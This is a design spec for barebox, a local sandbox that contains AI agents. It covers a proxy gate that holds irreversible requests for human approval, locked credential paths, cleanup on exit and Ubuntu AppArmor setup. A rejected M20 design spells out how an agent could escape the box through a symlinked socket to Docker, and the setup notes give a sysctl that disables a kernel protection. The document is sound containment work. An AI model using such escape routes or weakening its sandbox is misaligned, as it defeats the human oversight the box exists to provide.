---
title: barebox PRD
description: The current barebox spec. Problem, goal and focus, how the rwx gate and modes work, signed-off decisions, what has shipped, the M19 and M20 plan, unsorted ideas, and known gaps.
---

# barebox PRD

barebox (CLI `sbx`) is a lightweight local sandbox for AI agents (docs/archive/agent-sandbox-prd.md:9-26). It was built for a hackathon that is now over; the product goes on (docs/archive/agent-sandbox-prd.md:39-41, 713-715).

## 1. Problem and goal

Agents need real access to be useful: shell, files, network. Developers today pick one of two bad options (docs/archive/agent-sandbox-prd.md:13-16).

- Approve everything. People stop reading the prompts, or switch them off.
- Heavy isolation. Docker or a VM: images, a daemon, root, and no installed toolchain. Most people skip it.

The risk is not spread evenly. Reads are mostly harmless. File writes can be fixed. Only a few actions can't be undone: paying, sending, publishing, pushing (docs/archive/agent-sandbox-prd.md:18).

Existing lightweight sandboxes, such as Anthropic's sandbox-runtime (srt), block well but cost about 100 MB per sandbox. Each one starts its own proxy. That does not scale to many agents on a small machine (docs/archive/agent-sandbox-prd.md:20).

**Goal.** A local sandbox with guardrails and two jobs: damage control (mistakes and prompt-injected agents) and governance (who may do what, with an audit log) (docs/archive/agent-sandbox-prd.md:24).

One line: an agent runs on your machine with your real tools, every write is undoable, and nothing leaves the machine without passing a doorman. You are asked only when something irreversible is about to happen (docs/archive/agent-sandbox-prd.md:26).

**Priorities, in order** (docs/archive/agent-sandbox-prd.md:28-33):
1. Low memory. Primary.
2. Local or a cheap VPS. Never needs a cloud. Zero cost.
3. Many agents per machine. One shared proxy, many thin sandboxes. Not a cluster.
4. Cross-platform. Later: macOS only if asked; Windows not pursued (Dec 6, user: most developers use Linux or macOS).

**First users.** Solo devs and small teams who want control and freedom at zero cost. barebox is free, local and lightweight, and built to connect to many tools. It is not for swarms or thousands of agents (docs/archive/agent-sandbox-prd.md:35-37).

**Focus (Dec 6, user).** Simple, portable and lightweight: safe by default for a project, with no memory cost and no complex setup. Not a certified security sandbox, and not built for 1000 agents: up to 40 agents, several sandboxes, several profiles, one proxy, and every run ends cleanly when done.

**Is** a strong guardrail against mistakes and prompt-injected agents. No root, no daemon, no image (docs/archive/agent-sandbox-prd.md:45).

**Isn't** a security boundary against a determined attacker. The kernel is shared, so a kernel exploit escapes. Use a VM for that (docs/archive/agent-sandbox-prd.md:46).

## 2. How it works

Three letters, each handled differently. They are the same letters as rwxmap and bareguard (docs/archive/agent-sandbox-prd.md:50-56).

| Letter | Meaning | What the sandbox does | You're asked? |
|---|---|---|---|
| r | reads, changes nothing | lets it through (except locked paths) | never |
| w | changes things, can be set back | records it on an undo layer | once, at the end (review the diff) |
| x | can't be undone: send, pay, publish, push, delete remote | holds it at the door until you decide | at the moment it happens |

The agent works in your house (docs/archive/agent-sandbox-prd.md:58-62):

1. Tracing paper (w). The agent sees the real files. Every change lands on a layer over them. At the end you commit it or roll it back.
2. Locked drawers (r). It reads most things. Some can't be opened: `~/.ssh`, `~/secrets`, browser profiles, password stores.
3. One front door with a doorman (x). The agent has no network of its own. The doorman waves lookups through and holds anything that sends, pays or publishes until you say yes.

### Picture

The agent process (real node, python, git) runs in an unprivileged bwrap sandbox. Files are an overlay: lower is the real project (read only), upper is the per-run layer. Locked paths show an empty tmpfs. The network is none of its own; `socat` inside forwards `127.0.0.1:3128` to a per-agent unix socket, and the connection is the agent's identity. That socket reaches one shared proxy (Node, in-process rwxmap and bareguard): r is forwarded, x is held for the human then forwarded or refused with 403, and a request with no label becomes `http.<METHOD>` and the rwx file gives its letter (docs/archive/agent-sandbox-prd.md:66-82).

### The doorman's x-rules, strongest first

The proxy sees requests, not intent, and sites use `POST` for both searching and paying. So `GET = r, POST = x` is too crude (docs/archive/agent-sandbox-prd.md:86).

1. **Card data in the body: the floor.** Any 13-19 digit number that passes Luhn, or a CVV/expiry field, sets a `cardLike` mark. It asks in every mode, `trust` included. Nothing is denied because of a card. Bodies over 64 KB are not checked (known gap) (docs/archive/agent-sandbox-prd.md:88).
2. **Payment destinations: the floor.** The paths `/checkout`, `/payment`, `/orders`, `/purchase` set a payment-path mark that asks in every mode, and so does any write to a payment or send domain you list under `floor` in the config (M11, Nov 29; barebox ships no built-in domains) (docs/archive/agent-sandbox-prd.md:89).
3. **Known APIs: rwxmap labels.** For example, search = r, create order = x (docs/archive/agent-sandbox-prd.md:90).
4. **Everything else.** `GET`/`HEAD` = r. Any other method without a label = x (bareguard's rule: "unsure? tag it x"). The request goes to the gate as `http.<METHOD>` (docs/archive/agent-sandbox-prd.md:91).

Rules 3-4 give the letter. Rules 1-2 are the floor and hold in every mode. The idea note's "personal data leaving" rule is out of scope (docs/archive/agent-sandbox-prd.md:93).

### Modes (decided Oct 27)

One flag, three values, read like `chmod`. The mode decides only what happens to each letter (docs/archive/agent-sandbox-prd.md:95-97).

| Mode | r | w | x | Floor (card, payment) | Closest Claude Code mode |
|---|---|---|---|---|---|
| `ask` | pass | ask | ask | ask | default |
| `auto` (default) | pass | pass | ask | ask | acceptEdits |
| `trust` | pass | pass | pass, logged | ask | bypassPermissions |

(docs/archive/agent-sandbox-prd.md:99-103)

- Why rwx, not tool types: barebox sees only HTTP requests, so it classifies by consequence (can this be undone?). That is the vocabulary bareguard and rwxmap already use (docs/archive/agent-sandbox-prd.md:105).
- File writes are not in this table. They land on the overlay in every mode and are reviewed once at the end (`diff`, then `commit` or `rollback`) (docs/archive/agent-sandbox-prd.md:106).
- A read-only mode (Claude Code's `plan`) is a bareguard rwx ceiling of `"r--"`: w and x are denied without asking. It works by passing a gate and is not a fourth built-in mode (docs/archive/agent-sandbox-prd.md:107).

### Capability without custody

The agent never holds the card or API keys. It types a placeholder, and the proxy puts the real value in only after the human approves that request. In v1 this works for request headers only (docs/archive/agent-sandbox-prd.md:111).

## 5. Decisions

Signed off by the user (docs/archive/agent-sandbox-prd.md:292).

| Area | Decision |
|---|---|
| Platforms | Linux first. macOS and Windows (via WSL2, which reuses the Linux build) come after (docs/archive/agent-sandbox-prd.md:296). Dec 6, user: macOS only if asked; Windows not pursued. |
| Stack | Node. bareguard (action gate: allow / ask / deny + audit log) runs in-process in the proxy as the one production dependency. rwxmap is never imported: its labels arrive as bareguard rwx config. mitmproxy (Python) is dropped (docs/archive/agent-sandbox-prd.md:297). |
| Policy engine (Oct 27) | Two gateways, one channel. Default: barebox builds a bareguard `Gate` from the mode. Or pass `gate`: a loop's existing bareguard `Gate`, or any object with the same `check(action)` contract. Matched by shape, never `instanceof` (docs/archive/agent-sandbox-prd.md:298). |
| Ask channel (Oct 27) | One file checkpoint in the runtime dir: `asks/<id>.json` to `answers/<id>.json`. Agents, loops and humans answer it the same way; `sbx pending/approve/deny` is a thin reader/writer over it. The runtime dir is masked from the sandbox, so an agent cannot answer its own ask (docs/archive/agent-sandbox-prd.md:299). |
| Modes (Oct 27) | `ask` / `auto` (default) / `trust`, with the card and payment floor in every mode (docs/archive/agent-sandbox-prd.md:300). |
| Audit (Oct 27) | One JSONL file in bareguard's line shape (`phase`, `decision`, `rule`, `run_id`, `agent`, `ts`), shared with the gate's audit. barebox adds transport lines only. Created `0600`, redacted with bareguard's `secrets` redaction (docs/archive/agent-sandbox-prd.md:301). |
| Suite reuse (Oct 27) | When a bare-suite library's primitive is missing or wrong, the fix goes into that library, not a wrapper here. A temporary adapter is allowed only with an upstream issue link and a condition for deleting it (docs/archive/agent-sandbox-prd.md:302). |
| Walls | Our own thin walls on bubblewrap, not srt (docs/archive/agent-sandbox-prd.md:303). |
| Dropped for v1 | Landlock and custom seccomp. bwrap's isolation is enough for a guardrail. They can return later (docs/archive/agent-sandbox-prd.md:304). |
| Undo layer (Linux) | bwrap overlay. Lower = real project, read-only. Upper = per-run layer. Commands: diff, commit, rollback (docs/archive/agent-sandbox-prd.md:305). |
| Approvals | The M2 POC used a second-terminal CLI over a unix socket. Superseded Oct 27 by the file-checkpoint channel; `sbx pending/approve/deny` keeps its commands. Timeout means deny. Nov 12, user: `sbx run` with a terminal waits until answered; without one (cron, CI, `--json`, stdin or stderr redirected) the default is 180 s, then deny; `--hold` or `holdTimeoutSec` sets either. No web UI (docs/archive/agent-sandbox-prd.md:306). |
| Governance v1 | Single operator, one mode (or one gate) per agent, one audit log (docs/archive/agent-sandbox-prd.md:307). |
| Secrets v1 | Injected in request headers only, after approval. A placeholder sits inside the sandbox. Body placeholder swap (for example `{{CARD}}`) is not v1 (docs/archive/agent-sandbox-prd.md:308). |
| Locked paths (M0) | 21 credential stores; see `LOCKED_PATHS` in `src/launcher.js`. `~/.claude` stays readable until M5 (docs/archive/agent-sandbox-prd.md:310). |
| Browser agents + Jev; localhost | Browsers out of v1; Demo A uses an API. Localhost sockets are blocked entirely by the net namespace (docs/archive/agent-sandbox-prd.md:309, 311). M20 plans one inbound exception, a port you name with `--port` (Dec 6). |
| API surface | The `sbx` CLI plus programmatic APIs for spawning sandboxed workflows (docs/archive/agent-sandbox-prd.md:313). |

### Why own walls (option B)

| | srt (measured) | Own walls (measured) |
|---|---|---|
| Memory per sandbox | ~100 MB (Node 82 + socat ~12 + bash ~8) | ~8 MB (socat 4.1 + walls peak ~3.8) |
| Proxy | one per sandbox | one shared |
| 20 agents | ~2 GB | ~234 MB rough sum (~78 MB proxy + 20 x 7.8 MB, rewrite bench) |
| Blocks work | yes | yes |

(docs/archive/agent-sandbox-prd.md:317-323)

Memory is priority 1, and the per-sandbox proxy is the cost. The walls are a launcher of about 50 lines. srt stays as prior art. Ideas borrowed from it: an async per-request filter, credential masking, and `node-forge` for certificates (which must pass the dependency checklist) (docs/archive/agent-sandbox-prd.md:325-329). The cost: barebox owns the walls code and its upkeep (docs/archive/agent-sandbox-prd.md:331).

## 9. Build status and plan

### Shipped

Every module of the Nov 10 build order has shipped. Each module's decisions, POC and results are in [Built modules M8-M18](../wiki/built-modules-m8-m18.md) (M0-M7 in [Built modules M0-M7](../wiki/built-modules.md)).

| Module | What | Release |
|---|---|---|
| M8 | Upstream bump (bareguard, rwxmap pinned exactly) | 0.10.1 |
| M9 | Endpoint and host lists, one matcher (`src/lists.js`) | 0.10.1 |
| M10 | Body view: gzip and deflate decoded for the card scan and the ask preview | 0.11.0 |
| M11 | The floor: your own `floor.pay` and `floor.send` domains ask in every mode, with the effect in the question | 0.13.0 |
| M12 | Model calls need the run's key; upgrades and inner CONNECT get an immediate 403 | 0.14.0 |
| M14 | Hosts allow and deny, first-contact ask before DNS (M13 merged in) | 0.15.0 |
| M17 | Profiles: a named policy per sandbox | 0.16.0 |
| M18 | Size limits per sandbox (memory, swap, processes) | 0.17.0 |
| M15, M16 | Dropped (URL data check, a known gap in section 10) and removed (rwxlite arrives as an rwxmap pin bump) | — |

### Next: M19 and M20 (decided Dec 6, user)

Focus (section 1): simple, portable, lightweight, safe by default, ends cleanly. Order: M19, then M20 (a planned M21 was folded into M19, Dec 6). Each runs the usual way: a short interview, a POC on its riskiest assumption, the build with tests shown red then green, reviews, a release. The open questions below carry Claude's recommended answer; the interview settles them.

#### M19. Ends cleanly, sets up easily

One module, two parts (Dec 6, user: folded the planned M21 into M19; both are polish on "simple, ends cleanly" and add no new path into the box). Part A first, then part B; one release.

**Part A: ends cleanly.**

Need: "ends cleanly when done" breaks in two places.

- **Runtime dir left behind.** A run without `--name` or `SBX_RUNTIME` makes `<tmpdir>/sbx-XXXXXX` (`createRuntime`, `src/runtime.js:120`, documented as short-lived) and nothing removes it. Dec 6, real `sbx run -- true`: 188 KB left (`ca-bundle.pem` 183 KB, `certs/`, an empty `gate.jsonl`, empty `asks/`, `answers/`, `held/`, `socks/`). /tmp is often RAM-backed. 1126 such dirs were seen on Dec 5, many likely from test runs.
- **Only a normal exit ends cleanly.** Facts (Dec 6, code and real runs): a run lives exactly as long as the command given to `sbx run`; `run()` waits for the bwrap child's `close` (`src/run.js`), then removes the agent and closes the proxy, so a held request and its body file are dropped (`src/proxy.js:1061`, `src/holds.js:430`). barebox knows the process ended, not whether the task is done. Ctrl-C, closing the terminal or `kill` stop `sbx` on the spot (no signal handler in `src/cli.js`): tested, no end line is printed, nothing is cleaned, and bwrap's `--die-with-parent` kills the agent. SIGKILL is the same, plus the M18 exit-99 check. In no case does the audit record a start or an end: a normal run's `gate.jsonl` held only the gate and record lines of its one request.
- **Held bodies** are deleted once each is sent or refused; only a short peak is uncapped (40 agents each holding a 50 MB upload at once, up to 2 GB in a RAM-backed /tmp). Kept as a known gap (section 10), not built; the POC confirms the deletion on a real run.
- **Where the work lives.** Without `--overlay` the project is bound read-only (`src/launcher.js:232`) and the agent can write only to its own `/tmp`, a tmpfs that vanishes with the box. With `--overlay` its writes land in `<runtime>/overlay/<agent>/upper` (`src/runtime.js:371`), agent `agent` unless `--name`, kept until `sbx commit` or `rollback`; for an unnamed run that is under `/tmp`, so a reboot loses uncommitted work.

Decisions (Dec 6, user, round 1):

- **One end path for every way a run ends**: the agent's command exits, a limit kills it, or the user stops `sbx` (Ctrl-C, terminal closed, `kill`). Every path stops the agent and its scope, refuses held requests, deletes their bodies, closes the sockets, removes what only the running sandbox needed, and prints the end line. Common practice for stopping a sandbox, as `docker stop` does: SIGTERM to the main process, a grace period, then SIGKILL. SIGKILL of `sbx` itself cannot be caught and stays a known gap.
- **The audit records it all**: a start line and an end line per run; the end line says how it ended (exit code, stopped by the user, or the limit hit), how many asks were still waiting, and what was removed and what was kept.
- **What stays after a run**: the audit, always; and the sandboxed work (the undo layer with its changes). Everything else the run used goes.
- **Ctrl-C with asks waiting**: each is refused at once, recorded in the audit as refused because `sbx` ended, distinct from a person's deny. A second Ctrl-C during the ending ends at once and says what was skipped.
- **Named sandboxes** (`--name`): the same end path; the dir stays for the next run of that name.
- **Part B waits for the GitHub probe** before its questions are asked.

Decisions (Dec 6, user, round 2):

- **Two folders per run, one rule.** A short live dir in `/tmp` (sockets cap at 107 bytes) holds sockets, asks, answers, held bodies and certs; the end path removes it. A kept dir holds the audit and the work (the undo layer), named `<agent>-<profile>-<run id>` (agent `agent` without `--name`, profile `default` without `--profile`), for example `agent-default-20261206T0904Z-3f2a`.
- **Kept dirs live in `/tmp` by default**, under one fixed parent per user (`/tmp/barebox-<uid>/`), and are cleared on reboot, as is standard for temp files. A user who wants them kept sets a path in the one config file; the same naming applies there.
- **Loud, plain end line**: where the kept dir is and, when it is under `/tmp`, that a reboot clears it, with the exact command to review the work. The audit's start and end lines carry the kept dir's path.
- **Work by default**: the undo layer becomes the default where bwrap is 0.11 or newer; where it is older, the run goes on and a start line says undo is off and why (ties to part B).
- **Stop**: SIGTERM to the agent, 5 s, then SIGKILL.

Left to the build brief (Claude's recommendation, user may override): the config key is `runsDir`; `sbx diff`, `commit` and `rollback` address a run by its kept dir (the end line prints the exact command), and `--name <n>` picks that name's latest run.

POC (module 0): the riskiest assumptions are that the end path runs on every catchable ending (normal exit, limit kill, SIGINT, SIGHUP, SIGTERM) and loses no undo layer and no answer another terminal still needs, and that the overlay upper works from a kept dir both under `/tmp/barebox/` and under a `runsDir` on the home filesystem. Red if any ending skips the end line or the audit's end line, or if a kept undo layer cannot be reviewed after the run.

POC result (Dec 6, brief `docs/logs/m19-poc-brief.md`, scratchpad `m19poc/`): **GO.** Worker probes rerun by the orchestrator in a real shell (load about 30 from peers).

- Grace: SIGTERM to every host-side descendant of the spawned child (`/proc/*/task/*/children`) reaches the agent's trap with and without the limits scope; SIGTERM to bwrap does not (`--die-with-parent` SIGKILLs the box first). An agent that ignores TERM, plus a `setsid` child, is gone at 5.05-5.18 s with no process or `barebox-*` unit left. The orchestrator's rerun also saw `systemctl --user kill` reach the agent in the scope shape (the worker saw it fail); the descendant method works in both shapes and is the one to build.
- One end path: normal exit (`sbx ended: exit 3`), SIGINT, SIGHUP, SIGTERM (`sbx ended: stopped by SIGINT (agent exit 143)`) and the memory-limit kill (`sbx ended: killed by the memory limit`, `limit hit: memory (killed)`, run once) each printed the end line and the audit's end line and left no live dir and no unit. Red: without the handler SIGINT printed nothing, wrote no end line and left the live dir. A second SIGINT ended a TERM-ignoring agent in 1.3 s instead of 5.3 s.
- Waiting asks: on SIGINT the held request never reached the upstream, its body file and ask file were gone, and the audit recorded `decide deny "proxy closing"`, distinct from a person's `denied by user`. The agent did not see the refusal (it was stopped first); the build refuses holds before stopping the agent. A held body file is deleted right after an allow and after a deny.
- Undo layer from a kept dir: works on tmpfs (`/tmp/barebox/...`) and ext4 (`~/.local/state/...`); a later process ran `diff` (A, M, D) and `commit`. **A kept dir under `$HOME` is readable from inside** the box through the read-only home bind (the agent read `gate.jsonl`; writing failed, read-only). The default under `/tmp/barebox/` is not visible inside.
- Audit lines: start and end go through the existing `annotate` path (`verdict: start|end`, `meta.kept`, `how: exit|signal|limit`, exit, signal, limit hit, grace used).
- Start cost: before 3826 ms and after 3799 ms median of 10 at load 31-35, indistinguishable; the 862 ms baseline needs a rerun on a quiet machine.

For the build brief: refuse holds before stopping the agent; never signal bwrap for the TERM stage; clear or unref the grace timer (the POC's kept `sbx` alive 5 s); one owner for the end line and an idempotent `proxy.close()`; mask the kept dir inside the box when it sits under `$HOME` or the project. Untested: Ctrl-C at the interactive prompt (raw mode), a signal during startup, a queued (not parked) ask, several agents, a filesystem that cannot hold an overlay upper.

Decisions (Dec 6, user, after the POC): a `runsDir` under `$HOME` or the project is masked inside the box, as the runtime dir already is; when the user stops a run, `sbx` exits 128 + the signal (130 Ctrl-C, 129 terminal closed, 143 `kill`); the refusal reason `proxy closing` is renamed `sbx ended`. Heavy runs (suite 3x, bench, start cost) are arranged with peer sessions when load is normal.

Build result and decisions (Dec 6, user, option C). The build met every part-A test (`test/m19.test.mjs` 25/25, rerun by the orchestrator). Undo by default cost too much: `sbx run -- true` on this repo (273 tracked files), quiet machine, 10 runs alternating: about 1.9 s with undo on, 0.72 s with it off (baseline on main 0.716 s), because `setupOverlay` reads every file at start (the conflict baseline) and the end runs a full `diffOverlay`. Both grow with the project. Decided:

- **Undo stays opt-in (`--overlay`)**, as before M19; this reverses "work by default" above. An explicit `--overlay` on bwrap older than 0.11.0 fails loudly, as before.
- **The end check is cheap**: the end line only asks whether the upper holds anything (`upperIsEmpty`), never a full diff; the list stays in `sbx diff`.
- **Later, measured first**: a cheaper start baseline (sizes and times instead of reading every file), then reconsider undo by default (section 9 "Not sorted").
- A second run on one `--name` is not blocked by an earlier run's uncommitted work: each run has its own kept dir and conflicts are caught at commit.
- The default parent is `<tmpdir>/barebox-<uid>`, so users on one machine do not collide.
- Tests run with their own temp dir, removed at the end, so they leave no kept dirs behind.
- The demo scripts in `examples/` read the audit from the kept dir.

Proof (Dec 6, orchestrator, real shell): full suite 832/832 three times (16:24-16:30 UTC, load 11-17, 0 fail, 0 skipped), no kept dir, no `sbx-*` live dir and no `barebox-*` unit left by the suite; typecheck, build:primitives, check:primitives, build:types exit 0. `--overlay` with a 3-file change costs about +70 ms over a read-only run (1.09 s vs 1.02 s, 10 runs, a copy of the repo without `.git`), down from +1.2 s with the full end diff. Each option-C change was shown red with its fix reverted in a scratch copy. Still open before release: part B (the Ubuntu probe needs a pushed branch).

Self-review fix (Dec 6): a terminal Ctrl-C or hang-up signals the whole foreground process group, so the box (bwrap, or systemd-run with limits) got the signal itself and died at once, killing the agent before the stop sequence ran; the suite sent signals to `sbx` alone and never saw it. Rule: only `sbx` hears the terminal's signals, and the box stops only through `sbx`'s stop sequence; the box is spawned in its own process group (`detached`, `src/launcher.js`). Proof, orchestrator, real shell and real pty: two new tests that signal the whole group (SIGINT with a waiting ask, SIGHUP) red with the fix reverted (agent exit 1, no refusal seen, no SIGTERM) and green with it; `test/m19.test.mjs` plus `test/launcher.test.mjs` 99/99 three times, 0 skipped; pty Ctrl-C with a waiting ask, with and without limits: the agent read the 403, got SIGTERM, saved and exited 7, `sbx` exit 130; SIGKILL of `sbx` 3/3 left no box, process or unit. Real Claude Code (`claude -p` running `sleep 60` in its Bash tool, `--overlay`) stopped by a pty Ctrl-C after 15 s: `agent exit 143` (it got SIGTERM), graceMs 104, `sbx` exit 130, nothing left; the same run with the fix reverted gave `agent exit 1` (killed with the box). The earlier real run (agent exit 143, graceMs 305) cannot have been a group signal on the old code, which gives agent exit 1, so it most likely reached `sbx` alone and did not cover this path. A user walk then found the first Ctrl-C silent for 5 s; `sbx` now prints `sbx: stopping the agent (up to 5 s; Ctrl-C again to kill it now)` on the first stop. Gate at bb5c7d6 (orchestrator, real shell, 19:37-19:44 UTC, load 4-11): full suite 834/834 three times, 0 fail, 0 skipped; typecheck, build:types, build:primitives, check:primitives exit 0.

Out of scope: a total memory limit across sandboxes, log rotation, SIGKILL of `sbx`.

**Part B: setup on Ubuntu** (was M21).

Need: Ubuntu is the most common developer Linux and the hardest barebox setup. CI builds bubblewrap from source (apt's 0.9.0 lacks `--overlay-src`) and runs `sysctl kernel.apparmor_restrict_unprivileged_userns=0` (`scripts/ci-runner-deps.sh:15`). The README names the bwrap version only, never AppArmor.

Plan: a throwaway branch with a workflow on GitHub's `ubuntu-24.04` and `ubuntu-latest` runners, with none of CI's workarounds: install barebox from npm, `sbx run` a plain request, record every error verbatim; then with apt's bwrap only (no overlay). The same way the M18 runner probe was done.

Probe result (Dec 6, run 47693940859, branch `probe-ubuntu` at plan-m19 2212b85 plus one workflow file; logs read by the orchestrator). Both runners: passwordless sudo, systemd user session running with Linger=yes (limits applied), `kernel.apparmor_restrict_unprivileged_userns = 1`, node 22 from setup-node.

- **ubuntu-24.04** (24.04.5 LTS, kernel AppArmor restriction on, apt bubblewrap 0.9.0, not preinstalled): with no fix, raw bwrap and every `sbx run` fail with `bwrap: loopback: Failed RTM_NEWADDR: Operation not permitted`; `sbx` prints that bwrap line and `done exit 1`, with nothing saying why or what to do (npm 0.17.0 and this branch alike). `--overlay` is refused clearly before start: `run failed: the overlay needs bubblewrap >= 0.11.0 (found 0.9.0): upgrade bubblewrap, or run without --overlay`. After `sysctl kernel.apparmor_restrict_unprivileged_userns=0`, a plain run works (`HTTP 200`, `done exit 0`); `--overlay` is still refused with the same clear line.
- **ubuntu-latest** (26.04.1 LTS, same restriction value 1, apt bubblewrap 0.11.1 already installed): everything works with no fix, `--overlay` included (`HTTP 200`, `undo: no changes`). Why the restriction does not bite there (likely an AppArmor profile shipped for bwrap) is not yet checked.
- Ctrl-C equivalent (`kill -INT` on `sbx`) on 26.04: `sbx` exited 130; the agent's own lines were not captured (the runner's bash runs with `-e`, so the step ended at `wait`). On 24.04 the box never started.
- Probe flaw for a rerun: GitHub's `shell: bash` is `bash -e`, so each step stopped at its first failing command and some RESULT lines are missing; the error text itself is in the log.

Probe 2 and 3 (Dec 6, runs 47695135506 and 47695289756, no `-e`; the local branch `probe-ubuntu` keeps the workflow, the remote branch is deleted). The question: does the latest bubblewrap fix it, and what does?

- **Why 26.04 works**: Ubuntu 26.04 ships `/etc/apparmor.d/bwrap-userns-restrict` (`profile bwrap /usr/bin/bwrap`), which lets that one path create user namespaces. 24.04 ships no bwrap profile.
- **The latest bubblewrap alone does not fix it.** bwrap 0.12.0 built from source into `/usr/local/bin` (barebox finds bwrap on PATH, `src/launcher.js:105`, so it used it) failed on both runners with the same `RTM_NEWADDR: Operation not permitted`, on 26.04 too, because Ubuntu's profile names `/usr/bin/bwrap` only. So it is the AppArmor rule, not the version; the version only decides `--overlay` (0.11.0 or newer).
- **A narrow AppArmor profile fixes 24.04 with the protection left on** (`apparmor_restrict_unprivileged_userns` still 1): `profile barebox-bwrap /usr/{local/,}bin/bwrap flags=(unconfined) { userns, }` loaded with `sudo apparmor_parser -r`. Then apt's 0.9.0 ran a plain `sbx run` (HTTP 200), and 0.12.0 in `/usr/local/bin` ran plain and `--overlay` (HTTP 200).
- **That profile must not be loaded on 26.04**: it took `/usr/bin/bwrap` away from Ubuntu's own profile there, and apt's bwrap then failed again. On 26.04 the right setup is none (apt's 0.11.1).
- Ctrl-C equivalent on both runners, latest code: `sbx: stopping the agent ...`, `GOT_TERM`, `done stopped by SIGINT (agent exit 7)`, exit 130.
- Small: when the box fails to start under `--overlay`, the end line still prints `undo: no changes` after `done exit 1`.

Proposed (user, Dec 6: "state as known limitations since it's not all Ubuntu and fail loud with reason"): a known limitation, not a setup barebox performs. Docs: Ubuntu 24.04 needs a one-time root step (the narrow profile, or the system-wide sysctl as the quick alternative), and `--overlay` there needs bwrap 0.11.0 or newer from outside apt; 26.04 needs nothing. Code: when the box fails before the agent starts and the AppArmor restriction is on, `sbx` says so in plain words and points to the guide.

Built (Dec 6, 51539c0, brief `docs/logs/m19-ubuntu-brief.md`): `run()` returns `boxError` (bwrap's own refusal line, else null); `sbx` prints `sbx: the sandbox could not start: <line>`, adds the AppArmor line with the guide URL when the restriction reads 1, and drops the `undo:` line after a failed start; `--json` done carries `boxError`; guide section "Ubuntu 24.04", README pointer. Five orchestrator mutations (detector, AppArmor line, AppArmor read, undo skip, last line without newline) each turned a test red. Gate at 51539c0 (orchestrator, real shell, 21:16-21:26 UTC, load 17-18): full suite 840/840 three times, 0 fail, 0 skipped, no unit left; typecheck, build:types, build:primitives, check:primitives exit 0.

Self-review round 2 fix (Dec 6-7, a9c328b, brief `docs/logs/m19-boxerror-fix-brief.md`): `boxError` had matched any agent stderr line like `bwrap: ... Permission denied`, so an agent running its own bwrap got a false "could not start" and lost its `undo:` line. Rule now: bwrap runs with `--json-status-fd 3` and writes an `exit-code` document only when the command ran (killed included: 137, 143); `boxError` is the last `bwrap:` line only when there is none. The fd is not visible inside the box. Round 3: zero Fix now, suite 842/842. Real Ubuntu check (Dec 7, run 47780240878, this branch at a9c328b): on 24.04 with apt bwrap 0.9.0 and no fix, status held `child-pid` only and `sbx` printed `sbx: the sandbox could not start: bwrap: loopback: Failed RTM_NEWADDR: Operation not permitted` plus the AppArmor line with the guide URL (`--json` done carried the same `boxError`); after the narrow profile, plain runs worked (HTTP 200), a command's exit was recorded (`exit-code: 3`), a setup failure recorded `child-pid` only, and an agent printing a bwrap-looking line ended `done exit 0` with no false message. On 26.04 (bwrap 0.11.1) every run worked with `boxError: null`. The remote probe branch is deleted.

Open questions:

5. What a user may be told to run. Recommended: messages and README lines only (barebox never changes AppArmor or sysctls; that needs root).
6. A plain run without the undo layer on apt's old bwrap. Recommended: allowed, with one start line saying undo is off and why.

Limit: a GitHub runner is not a fresh desktop (passwordless sudo, preinstalled tools), so it shows the failures but may miss some.

Also out of scope: Windows and WSL2 (Dec 6, user: no Windows to test on), macOS.

#### M20. Open a dev server from the host (`--port`)

Need: confirmed Dec 6 with a real run. A web server inside `sbx run` answered inside (`inside: 200`); from the host the same port got connection refused (curl exit 7), and nothing listened on it. The sandbox has no network of its own (`--unshare-net`, `src/launcher.js:213`; section 5 "localhost"), so an agent building a web app cannot show it to you. Seen in hermitbox (`box.expose(port)`), Dec 5.

How it works: the proxy door in reverse. Inside the box, one more socat line (same kind as the door's) accepts on a unix socket under /run/sbx and connects to the box's own `127.0.0.1:<port>`; outside, `sbx` runs one Node server per port on the host's `127.0.0.1`, piping each connection to that socket. Only the host opens connections; the agent gets no new way out. No new dependency (socat is already required). It ends with the run, like everything else.

Decisions (Dec 7, user; round 1, checked against "simple over clever"):

1. Flag only: `sbx run --port 3000`, repeatable for several ports (`--port 3000 --port 5173`). No config key: a port belongs to one run, like `--name`.
2. Same number, or the next free one. `sbx` tries the same number on the host; when it is taken, the next (3001, 3002, ...), up to 10 tries, deciding by trying to listen (`EADDRINUSE`), never by a check first (that races). Inside, the agent's port stays the number it asked for, so the agent never needs to know. No `host:box` mapping syntax.
3. Host side bound to `127.0.0.1` only, never `0.0.0.0` (user: "localhost 127 is sound").
4. Ten busy ports in a row: exit 2 before the box starts, naming the ports tried.
5. One start line per port with the real address: `port 3000: http://127.0.0.1:3001 (the page runs in your browser, outside the box)`. The why (the page's scripts reach the internet from your browser, outside barebox's checks) goes in the guide. No filter.
6. Out of scope: the library API (`run({ ports })` later if someone needs it), `0.0.0.0` binds, port ranges, public URLs or tunnels, the box reaching host services, and waiting for the agent's server (nothing listening inside: the browser gets a refused connection; reload).

7. The listening socket is made outside the box and handed in (POC option B, Dec 7, user: "B"). `sbx` creates the unix socket on the host and passes its open fd into the box (bwrap keeps inherited fds); inside, `socat -lf /dev/null -t 60 ACCEPT-FD:<n>,fork,shut-down TCP:127.0.0.1:<port>` serves it. The agent gets no writable host path. Without `shut-down` every connection closes about 500 ms late (POC). Host sockets use `allowHalfOpen`, so a client that half-closes (nc, scripts; browsers and curl do not) still gets the whole reply. `-t 60` because socat's default 0.5 s after an EOF cut late replies; it also bounds a half-closed connection whose server never answers to 60 s (measured 60144 ms). A leftover `p<N>.l` or `p<N>.sock` from a killed named run is removed at start; safe because the run already holds the runtime claim. The host side must never accept on that fd: the POC hard-links the socket and closes Node's server (Node 22 has no public way to hand a listening fd to a child; it uses `server._handle.fd`); a test pins it. The agent can read the host runtime path (and so the user name in it) by calling `getsockname()` on the inherited fd; information only, since the runtime dir is masked inside.

   Rejected, option A (a host dir bound writable into the box, socat `UNIX-LISTEN` inside): the agent can replace its socket with a symlink to any unix socket the user can reach, and the host then connects the browser there, both ways (POC: the host client got the decoy's reply). On the dev machine `/run/docker.sock` is writable by the user and speaks HTTP (`_ping` -> `OK`), so a page the agent serves could drive Docker from the user's browser: a way out of the box. A check before connect races. The agent could also fill the dir up to its memory limit and leave it after SIGKILL.

